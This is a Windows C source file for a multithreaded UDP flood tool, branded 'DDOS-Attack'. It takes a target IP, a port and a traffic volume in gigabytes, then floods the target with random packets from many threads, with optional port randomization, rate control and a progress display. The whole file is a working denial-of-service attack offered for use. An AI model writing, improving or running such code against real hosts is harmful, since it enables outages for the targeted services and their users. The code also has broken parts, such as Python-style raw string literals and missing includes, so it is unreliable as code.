#define _CRT_SECURE_NO_WARNINGS

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0600
#endif

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>
#include <limits.h>
#include <errno.h>
#include <io.h>
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <process.h>
#include <stdbool.h>

#pragma comment(lib, "ws2_32.lib")

// ======================== Constants ========================
#define MAX_BURST_SIZE 256          // Prevent stack overflow
#define MAX_THREADS 1024            // Prevent creating too many threads
#define MAX_RATE_LIMIT 3600.0       // Rate limit upper bound (seconds)
#define STAT_FLUSH_INTERVAL 32      // Flush stats every N packets (finer than burst)
#define MAX_GB 1048576.0            // 1 PB; reject anything larger

// ======================== Config structure ========================
typedef struct {
    char *target_ip;
    int target_port;
    long long total_packets;
    int packet_size;
    int num_threads;
    int burst_size;
    double rate_limit;
    int duration;
    int src_port_base;
    bool random_target_port;
    bool no_prealloc;
    char *log_file;
    bool no_interactive;
    int max_retries;
} Config;

static Config g_config;

// ======================== Shared statistics (atomic) ========================
// Note: use Interlocked family; must be 64-bit aligned
static volatile LONG64 total_sent = 0;
static volatile LONG64 total_bytes = 0;
static volatile LONG64 total_dropped = 0;

// Stop flag uses LONG + Interlocked to guarantee cross-thread visibility
static volatile LONG stop_flag = 0;

#define SET_STOP()      InterlockedExchange(&stop_flag, 1)
#define IS_STOPPED()    (InterlockedCompareExchange(&stop_flag, 0, 0) != 0)
#define GET_SENT()      InterlockedCompareExchange64(&total_sent, 0, 0)
#define GET_BYTES()     InterlockedCompareExchange64(&total_bytes, 0, 0)
#define GET_DROPPED()   InterlockedCompareExchange64(&total_dropped, 0, 0)

// ======================== Pre-allocated address array ========================
static struct sockaddr_in *port_addrs = NULL;

// ======================== Logging ========================
static FILE *log_fp = NULL;

// Fix: each va_start must be paired with a va_end
static void log_msg(const char *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    vprintf(fmt, args);
    va_end(args);

    if (log_fp) {
        va_list args2;
        va_start(args2, fmt);
        vfprintf(log_fp, fmt, args2);
        va_end(args2);
        fflush(log_fp);
    }
}

// ======================== Ctrl+C handler ========================
static BOOL WINAPI console_ctrl_handler(DWORD ctrl_type) {
    if (ctrl_type == CTRL_C_EVENT || ctrl_type == CTRL_BREAK_EVENT) {
        SET_STOP();
        log_msg("\n[!] Ctrl+C received, stopping...\n");
        return TRUE;
    }
    return FALSE;
}

// ======================== Clear screen ========================
static void clear_screen(void) {
    system("cls");
}

// ======================== Banner ========================
static void show_banner(void) {
    clear_screen();
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("M       MMM M       MMM MMM     MMM MM       MM   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M  MMMMM  M   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M M        MM   Sucodesu\n");
    printf("M  MMMMM  M M  MMMMM  M M  MMMMM  M MMMMMMM   M   Sucodesu\n");
    printf("M  MMMM   M M  MMMM   M M   MMM   M M   MMM   M   Sucodesu\n");
    printf("M        MM M        MM MMM     MMM MM       MM   Sucodesu\n");
    printf("MMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMMM   Sucodesu\n");
    printf("\n");
    printf("======================= WARNING ========================\n");
    printf("You are crossing the legal and ethical boundary. Exit now, or wait 3 seconds.\n");
    printf("========================================================\n");
    Sleep(1000);
    for (int i = 3; i > 0; i--) {
        printf("%d\n", i);
        Sleep(1000);
    }
    printf("Starting...\n");
    Sleep(500);

    clear_screen();
    int ret = system("figlet DDOS-Attack 2>nul");
    if (ret != 0) {
        printf(r" ____  ____   ___  ____          _   _   _             _     \n");
        printf(r"|  _ \|  _ \ / _ \/ ___|        / \ | |_| |_ __ _  ___| | __ \n");
        printf(r"| | | | | | | | | \___ \ _____ / _ \| __| __/ _` |/ __| |/ / \n");
        printf(r"| |_| | |_| | |_| |___) |_____/ ___ \ |_| || (_| | (__|   <  \n");
        printf(r"|____/|____/ \___/|____/     /_/   \_\__|\__\__,_|\___|_|\_\ \n");
    }
    printf("Author  : Su-StackTrace\n");
    printf("GitHub  : https://github.com/BC-809/DDoS-Attack_t3g85hxb670.git\n\n");
}

// ======================== Usage ========================
static void print_usage(const char *prog) {
    fprintf(stderr,
        "Usage: %s -t <targetIP> -p <port> -g <GB> [options]\n"
        "  -t, --target        Target IP address\n"
        "  -p, --port          Target UDP port\n"
        "  -g, --gb            Total traffic (GB)\n"
        "  -P, --processes     Thread count (default 4, max %d)\n"
        "  -T  --threads       Same as -P\n"
        "  -b, --burst         Packets per burst (max %d, default 50)\n"
        "  -r, --rate          Rate limit (seconds per burst, default 0, max %.0f)\n"
        "  -d, --duration      Attack duration (seconds, 0 = until finished)\n"
        "  -s, --src-port      Source port base (offset per thread)\n"
        "      --size          Packet size (bytes, 64-65507, default 1490)\n"
        "      --random-port   Randomize target port per packet\n"
        "      --no-prealloc   Disable pre-allocation (saves memory, slightly slower)\n"
        "      --log           Log file path\n"
        "      --no-interactive Skip confirmation\n"
        "      --max-retries   Max retry count (default 3)\n"
        "  -h, --help          Show this help\n",
        prog, MAX_THREADS, MAX_BURST_SIZE, MAX_RATE_LIMIT);
    exit(1);
}

// ======================== Strict numeric parsing ========================
static bool parse_int(const char *s, long long minv, long long maxv, long long *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    long long v = strtoll(s, &end, 10);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

static bool parse_double(const char *s, double minv, double maxv, double *out) {
    if (!s || !*s) return false;
    errno = 0;
    char *end = NULL;
    double v = strtod(s, &end);
    if (errno == ERANGE) return false;
    if (end == s || *end != '\0') return false;
    if (v < minv || v > maxv) return false;
    *out = v;
    return true;
}

// ======================== Argument parsing ========================
static void parse_args(int argc, char **argv) {
    g_config.target_ip = NULL;
    g_config.target_port = 0;
    g_config.total_packets = 0;
    g_config.packet_size = 1490;
    g_config.num_threads = 4;
    g_config.burst_size = 50;
    g_config.rate_limit = 0.0;
    g_config.duration = 0;
    g_config.src_port_base = -1;
    g_config.random_target_port = false;
    g_config.no_prealloc = false;
    g_config.log_file = NULL;
    g_config.no_interactive = false;
    g_config.max_retries = 3;

    double gb = 0.0;
    long long ll_tmp = 0;

    for (int i = 1; i < argc; i++) {
        char *arg = argv[i];

        if (strcmp(arg, "-h") == 0 || strcmp(arg, "--help") == 0) {
            print_usage(argv[0]);
        }
        else if (strcmp(arg, "-t") == 0 || strcmp(arg, "--target") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-t missing argument\n"); exit(1); }
            free(g_config.target_ip);
            g_config.target_ip = _strdup(argv[++i]);
            if (!g_config.target_ip) { fprintf(stderr, "Memory allocation failed\n"); exit(1); }
        }
        else if (strcmp(arg, "-p") == 0 || strcmp(arg, "--port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-p missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], 1, 65535, &ll_tmp)) {
                fprintf(stderr, "-p port must be 1-65535, got: %s\n", argv[i]);
                exit(1);
            }
            g_config.target_port = (int)ll_tmp;
        }
        else if (strcmp(arg, "-g") == 0 || strcmp(arg, "--gb") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-g missing argument\n"); exit(1); }
            if (!parse_double(argv[++i], 0.000001, MAX_GB, &gb)) {
                fprintf(stderr, "-g traffic must be 0.000001 - %.0f GB, got: %s\n", MAX_GB, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-P") == 0 || strcmp(arg, "--processes") == 0 ||
                 strcmp(arg, "-T") == 0 || strcmp(arg, "--threads") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "%s missing argument\n", arg); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_THREADS, &ll_tmp)) {
                fprintf(stderr, "%s thread count must be 1-%d, got: %s\n", arg, MAX_THREADS, argv[i]);
                exit(1);
            }
            g_config.num_threads = (int)ll_tmp;
        }
        else if (strcmp(arg, "-b") == 0 || strcmp(arg, "--burst") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-b missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], 1, MAX_BURST_SIZE, &ll_tmp)) {
                fprintf(stderr, "-b burst size must be 1-%d, got: %s\n", MAX_BURST_SIZE, argv[i]);
                exit(1);
            }
            g_config.burst_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "-r") == 0 || strcmp(arg, "--rate") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-r missing argument\n"); exit(1); }
            if (!parse_double(argv[++i], 0.0, MAX_RATE_LIMIT, &g_config.rate_limit)) {
                fprintf(stderr, "-r rate must be 0-%.0f seconds, got: %s\n", MAX_RATE_LIMIT, argv[i]);
                exit(1);
            }
        }
        else if (strcmp(arg, "-d") == 0 || strcmp(arg, "--duration") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-d missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 86400 * 7, &ll_tmp)) {
                fprintf(stderr, "-d duration must be 0-604800 seconds, got: %s\n", argv[i]);
                exit(1);
            }
            g_config.duration = (int)ll_tmp;
        }
        else if (strcmp(arg, "-s") == 0 || strcmp(arg, "--src-port") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "-s missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], -1, 65535, &ll_tmp)) {
                fprintf(stderr, "-s source port must be -1 or 1-65535, got: %s\n", argv[i]);
                exit(1);
            }
            if (ll_tmp == 0) {
                fprintf(stderr, "-s source port cannot be 0\n");
                exit(1);
            }
            g_config.src_port_base = (int)ll_tmp;
        }
        else if (strcmp(arg, "--size") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--size missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], 64, 65507, &ll_tmp)) {
                fprintf(stderr, "--size packet size must be 64-65507, got: %s\n", argv[i]);
                exit(1);
            }
            g_config.packet_size = (int)ll_tmp;
        }
        else if (strcmp(arg, "--random-port") == 0) {
            g_config.random_target_port = true;
        }
        else if (strcmp(arg, "--no-prealloc") == 0) {
            g_config.no_prealloc = true;
        }
        else if (strcmp(arg, "--log") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--log missing argument\n"); exit(1); }
            free(g_config.log_file);
            g_config.log_file = _strdup(argv[++i]);
            if (!g_config.log_file) { fprintf(stderr, "Memory allocation failed\n"); exit(1); }
        }
        else if (strcmp(arg, "--no-interactive") == 0) {
            g_config.no_interactive = true;
        }
        else if (strcmp(arg, "--max-retries") == 0) {
            if (i + 1 >= argc) { fprintf(stderr, "--max-retries missing argument\n"); exit(1); }
            if (!parse_int(argv[++i], 0, 1000, &ll_tmp)) {
                fprintf(stderr, "--max-retries must be 0-1000, got: %s\n", argv[i]);
                exit(1);
            }
            g_config.max_retries = (int)ll_tmp;
        }
        else {
            fprintf(stderr, "Unknown argument: %s\n", arg);
            print_usage(argv[0]);
        }
    }

    if (!g_config.target_ip || g_config.target_port == 0 || gb <= 0.0) {
        fprintf(stderr, "Missing required arguments (-t, -p, -g).\n");
        print_usage(argv[0]);
    }

    // Overflow-safe total packet count
    // gb max 1048576, packet_size min 64, result max ~1.7e13, far below LLONG_MAX
    double total_bytes_d = gb * 1024.0 * 1024.0 * 1024.0;
    double total_packets_d = total_bytes_d / (double)g_config.packet_size;
    if (total_packets_d < 1.0 || total_packets_d > 9.0e15) {
        fprintf(stderr, "Packet count out of reasonable range: %.0f\n", total_packets_d);
        exit(1);
    }
    g_config.total_packets = (long long)total_packets_d;
}

// ======================== Incremental stats helper (removes duplication) ========================
typedef struct {
    long long sent;
    long long bytes;
    long long dropped;
    long long last_sent;
    long long last_bytes;
    long long last_dropped;
    long long last_flush;   // sent count at last flush
} LocalStats;

static void stats_init(LocalStats *s) {
    memset(s, 0, sizeof(*s));
}

// Called after each successful send; flushes when threshold reached
static void stats_after_send(LocalStats *s, int packet_size) {
    s->sent++;
    s->bytes += packet_size;
    if (s->sent - s->last_flush >= STAT_FLUSH_INTERVAL) {
        long long d_sent = s->sent - s->last_sent;
        long long d_bytes = s->bytes - s->last_bytes;
        long long d_dropped = s->dropped - s->last_dropped;
        if (d_sent > 0)    InterlockedAdd64(&total_sent, d_sent);
        if (d_bytes > 0)   InterlockedAdd64(&total_bytes, d_bytes);
        if (d_dropped > 0) InterlockedAdd64(&total_dropped, d_dropped);
        s->last_sent = s->sent;
        s->last_bytes = s->bytes;
        s->last_dropped = s->dropped;
        s->last_flush = s->sent;
    }
}

static void stats_after_drop(LocalStats *s) {
    s->dropped++;
}

// Must be called before thread exit to flush any remaining delta
static void stats_final_flush(LocalStats *s) {
    long long d_sent = s->sent - s->last_sent;
    long long d_bytes = s->bytes - s->last_bytes;
    long long d_dropped = s->dropped - s->last_dropped;
    if (d_sent > 0)    InterlockedAdd64(&total_sent, d_sent);
    if (d_bytes > 0)   InterlockedAdd64(&total_bytes, d_bytes);
    if (d_dropped > 0) InterlockedAdd64(&total_dropped, d_dropped);
    s->last_sent = s->sent;
    s->last_bytes = s->bytes;
    s->last_dropped = s->dropped;
}

// ======================== Send (retry only on WSAEWOULDBLOCK) ========================
static bool send_with_retry(SOCKET sockfd, const void *buf, size_t len,
                            const struct sockaddr *dest, socklen_t addrlen,
                            int max_retries) {
    int attempts = 0;
    while (attempts < max_retries) {
        int n = sendto(sockfd, (const char*)buf, (int)len, 0, dest, addrlen);
        if (n > 0) return true;
        if (n == SOCKET_ERROR) {
            int err = WSAGetLastError();
            if (err == WSAEWOULDBLOCK) {
                attempts++;
                Sleep(1);
                continue;
            }
            return false;
        }
        attempts++;
    }
    return false;
}

// ======================== Thread function ========================
static unsigned __stdcall sender_thread(void *arg) {
    long thread_id = (long)arg;

    SOCKET sockfd = socket(AF_INET, SOCK_DGRAM, 0);
    if (sockfd == INVALID_SOCKET) {
        log_msg("Thread %ld: socket creation failed (%d)\n", thread_id, WSAGetLastError());
        return 1;
    }

    // Key fix: set non-blocking, so the WSAEWOULDBLOCK retry logic actually works
    u_long nonblocking = 1;
    if (ioctlsocket(sockfd, FIONBIO, &nonblocking) == SOCKET_ERROR) {
        log_msg("Thread %ld: failed to set non-blocking (%d)\n", thread_id, WSAGetLastError());
    }

    // Bind source port
    if (g_config.src_port_base >= 0) {
        int src_port = g_config.src_port_base + (int)thread_id;
        if (src_port > 65535) {
            log_msg("Thread %ld: source port %d out of range, skipping bind, using random port\n",
                    thread_id, src_port);
        } else {
            struct sockaddr_in src_addr = {0};
            src_addr.sin_family = AF_INET;
            src_addr.sin_port = htons((u_short)src_port);
            src_addr.sin_addr.s_addr = INADDR_ANY;
            if (bind(sockfd, (struct sockaddr*)&src_addr, sizeof(src_addr)) == SOCKET_ERROR) {
                log_msg("Thread %ld: bind to port %d failed (%d), using random port\n",
                        thread_id, src_port, WSAGetLastError());
            }
        }
    }

    // Target address
    struct sockaddr_in target_addr = {0};
    target_addr.sin_family = AF_INET;
    target_addr.sin_port = htons((u_short)g_config.target_port);
    inet_pton(AF_INET, g_config.target_ip, &target_addr.sin_addr);

    // Payload
    unsigned char *payload = (unsigned char*)malloc(g_config.packet_size);
    if (!payload) {
        closesocket(sockfd);
        log_msg("Thread %ld: malloc failed\n", thread_id);
        return 1;
    }

    // Independent seed (rand_s gives crypto-strength seed, then rand_r for speed)
    unsigned int seed = 0;
    rand_s(&seed);
    seed ^= (unsigned int)GetTickCount() ^ (unsigned int)thread_id;
    for (int i = 0; i < g_config.packet_size; i++) {
        payload[i] = (unsigned char)(rand_r(&seed) & 0xff);
    }

    // Packets this thread is responsible for
    long long packets_to_send = g_config.total_packets / g_config.num_threads;
    if (thread_id < g_config.total_packets % g_config.num_threads) {
        packets_to_send++;
    }

    LocalStats st;
    stats_init(&st);

    while (!IS_STOPPED() && st.sent < packets_to_send) {
        int to_send = g_config.burst_size;
        if (st.sent + to_send > packets_to_send) {
            to_send = (int)(packets_to_send - st.sent);
        }

        if (g_config.random_target_port) {
            for (int i = 0; i < to_send; i++) {
                if (IS_STOPPED() || st.sent >= packets_to_send) break;
                int port = 1 + (rand_r(&seed) % 65535);
                if (g_config.no_prealloc || port_addrs == NULL) {
                    target_addr.sin_port = htons((u_short)port);
                } else {
                    target_addr = port_addrs[port];
                }
                bool ok = send_with_retry(sockfd, payload, g_config.packet_size,
                                          (struct sockaddr*)&target_addr,
                                          sizeof(target_addr), g_config.max_retries);
                if (ok) {
                    stats_after_send(&st, g_config.packet_size);
                } else {
                    stats_after_drop(&st);
                }
            }
        } else {
            for (int i = 0; i < to_send; i++) {
                if (IS_STOPPED() || st.sent >= packets_to_send) break;
                bool ok = send_with_retry(sockfd, payload, g_config.packet_size,
                                          (struct sockaddr*)&target_addr,
                                          sizeof(target_addr), g_config.max_retries);
                if (ok) {
                    stats_after_send(&st, g_config.packet_size);
                } else {
                    stats_after_drop(&st);
                }
            }
        }

        // Flush at every burst boundary to keep data from lagging
        stats_final_flush(&st);

        if (g_config.rate_limit > 0.0) {
            DWORD ms = (DWORD)(g_config.rate_limit * 1000.0);
            if (ms == 0 && g_config.rate_limit > 0.0) ms = 1;
            Sleep(ms);
        }
    }

    stats_final_flush(&st);

    free(payload);
    closesocket(sockfd);
    return 0;
}

// ======================== Main ========================
int main(int argc, char **argv) {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) {
        fprintf(stderr, "WSAStartup failed\n");
        return 1;
    }

    parse_args(argc, argv);

    if (g_config.log_file) {
        log_fp = fopen(g_config.log_file, "a");
        if (!log_fp) {
            fprintf(stderr, "Warning: cannot open log file '%s', continuing.\n", g_config.log_file);
        } else {
            time_t now = time(NULL);
            fprintf(log_fp, "\n--- Attack session started at %s", ctime(&now));
            fflush(log_fp);
        }
    }

    SetConsoleCtrlHandler(console_ctrl_handler, TRUE);

    show_banner();

    // IP validation
    struct sockaddr_in test_addr = {0};
    if (inet_pton(AF_INET, g_config.target_ip, &test_addr.sin_addr) != 1) {
        log_msg("[!] Invalid target IP.\n");
        goto cleanup;
    }
    if (g_config.target_port < 1 || g_config.target_port > 65535) {
        log_msg("[!] Port out of range.\n");
        goto cleanup;
    }

    // Pre-allocation
    if (g_config.random_target_port && !g_config.no_prealloc) {
        port_addrs = (struct sockaddr_in*)malloc(65536 * sizeof(struct sockaddr_in));
        if (!port_addrs) {
            log_msg("[!] Memory allocation failed, will use non-preallocated mode.\n");
            g_config.no_prealloc = true;
        } else {
            memset(port_addrs, 0, 65536 * sizeof(struct sockaddr_in));
            for (int i = 1; i <= 65535; i++) {
                port_addrs[i].sin_family = AF_INET;
                port_addrs[i].sin_port = htons((u_short)i);
                port_addrs[i].sin_addr = test_addr.sin_addr;
            }
            log_msg("[>] Random port pre-allocation enabled (65535 addresses).\n");
        }
    }

    log_msg("\n[>] Attack summary:\n");
    log_msg("    Target: %s:%d (UDP)\n", g_config.target_ip, g_config.target_port);
    log_msg("    Total packets: %lld\n", g_config.total_packets);
    log_msg("    Packet size: %d bytes\n", g_config.packet_size);
    log_msg("    Threads: %d\n", g_config.num_threads);
    if (g_config.src_port_base >= 0)
        log_msg("    Source port base: %d (offset per thread)\n", g_config.src_port_base);
    if (g_config.rate_limit > 0.0)
        log_msg("    Rate limit: %.3f seconds per burst\n", g_config.rate_limit);
    if (g_config.duration > 0)
        log_msg("    Duration: %d seconds\n", g_config.duration);
    if (g_config.random_target_port) {
        log_msg("    Random target port: ON");
        if (port_addrs && !g_config.no_prealloc)
            log_msg(" (with pre-allocation)\n");
        else
            log_msg(" (without pre-allocation)\n");
    }
    log_msg("    Burst size: %d\n", g_config.burst_size);
    log_msg("    Max retries: %d\n", g_config.max_retries);
    log_msg("    Non-blocking socket: enabled (WSAEWOULDBLOCK retry works)\n");
    log_msg("    sendmmsg: not supported (Windows falls back to sendto)\n");

    // Interactive confirmation (strict match on "yes")
    if (!g_config.no_interactive) {
        printf("\n[!] Confirm attack (yes/no): ");
        fflush(stdout);
        char buf[32];
        if (!fgets(buf, sizeof(buf), stdin)) {
            log_msg("[>] Cancelled.\n");
            goto cleanup;
        }
        // Strip trailing newline
        char *nl = strchr(buf, '\n');
        if (nl) *nl = '\0';
        if (strcmp(buf, "yes") != 0) {
            log_msg("[>] Cancelled.\n");
            goto cleanup;
        }
    }

    // Thread handles
    HANDLE *threads = (HANDLE*)malloc(g_config.num_threads * sizeof(HANDLE));
    if (!threads) {
        log_msg("[!] Thread allocation failed\n");
        goto cleanup;
    }
    memset(threads, 0, g_config.num_threads * sizeof(HANDLE));

    LARGE_INTEGER freq, start_ts, now_ts;
    QueryPerformanceFrequency(&freq);
    QueryPerformanceCounter(&start_ts);

    int created = 0;
    for (int i = 0; i < g_config.num_threads; i++) {
        threads[i] = (HANDLE)_beginthreadex(NULL, 0, sender_thread, (void*)(long)i, 0, NULL);
        if (!threads[i]) {
            log_msg("[!] Failed to create thread %d\n", i);
            break;
        }
        created++;
    }

    if (created < g_config.num_threads) {
        SET_STOP();
        log_msg("[!] Some threads failed to start, attack aborted. Waiting for created threads to exit...\n");
        if (created > 0) {
            WaitForMultipleObjects(created, threads, TRUE, 5000);
        }
        for (int i = 0; i < created; i++) {
            if (threads[i]) CloseHandle(threads[i]);
        }
        free(threads);
        goto cleanup;
    }

    // Progress monitor
    // Use \n instead of \r when not a TTY, to avoid scrambled redirected logs
    int is_tty = _isatty(_fileno(stdout));
    char progress_end = is_tty ? '\r' : '\n';

    while (!IS_STOPPED()) {
        long long sent = GET_SENT();
        if (sent >= g_config.total_packets) break;
        if (g_config.duration > 0) {
            QueryPerformanceCounter(&now_ts);
            double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
            if (elapsed >= g_config.duration) {
                SET_STOP();
                break;
            }
        }
        if (sent > 0) {
            QueryPerformanceCounter(&now_ts);
            double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
            if (elapsed < 0.001) elapsed = 0.001;
            double progress = (double)sent / g_config.total_packets * 100.0;
            int bar_len = 30;
            int filled = (int)(bar_len * progress / 100.0);
            if (filled < 0) filled = 0;
            if (filled > bar_len) filled = bar_len;
            char bar[31];
            memset(bar, '=', filled);
            memset(bar + filled, '-', bar_len - filled);
            bar[bar_len] = '\0';
            double eta = (elapsed / (double)sent) * (double)(g_config.total_packets - sent);
            double rate = (double)sent / elapsed;
            double data_gb = (double)GET_BYTES() / (1024.0 * 1024 * 1024);
            long long dropped = GET_DROPPED();
            printf("[%s] %.1f%% | %lld/%lld packets | %.3f GB | Rate: %.1f pps | Dropped: %lld | ETA: %.0fs%c",
                   bar, progress, sent, g_config.total_packets, data_gb, rate, dropped, eta,
                   progress_end);
            fflush(stdout);
        }
        Sleep(500);
    }

    SET_STOP();
    if (is_tty) printf("\n");

    WaitForMultipleObjects(g_config.num_threads, threads, TRUE, 5000);
    for (int i = 0; i < g_config.num_threads; i++) {
        if (threads[i]) CloseHandle(threads[i]);
    }
    free(threads);

    QueryPerformanceCounter(&now_ts);
    double elapsed = (double)(now_ts.QuadPart - start_ts.QuadPart) / freq.QuadPart;
    long long final_sent = GET_SENT();
    long long final_bytes = GET_BYTES();
    long long final_dropped = GET_DROPPED();
    log_msg("\n[>] Attack finished.\n");
    log_msg("    Packets sent: %lld\n", final_sent);
    log_msg("    Packets dropped: %lld\n", final_dropped);
    log_msg("    Total data: %.4f GB\n", (double)final_bytes / (1024.0 * 1024 * 1024));
    log_msg("    Elapsed: %.2f seconds\n", elapsed);
    if (elapsed > 0.0) {
        log_msg("    Average rate: %.1f pps\n", (double)final_sent / elapsed);
    }

cleanup:
    if (port_addrs) { free(port_addrs); port_addrs = NULL; }
    if (g_config.target_ip) { free(g_config.target_ip); g_config.target_ip = NULL; }
    if (g_config.log_file) { free(g_config.log_file); g_config.log_file = NULL; }
    if (log_fp) { fclose(log_fp); log_fp = NULL; }
    WSACleanup();
    return 0;
}
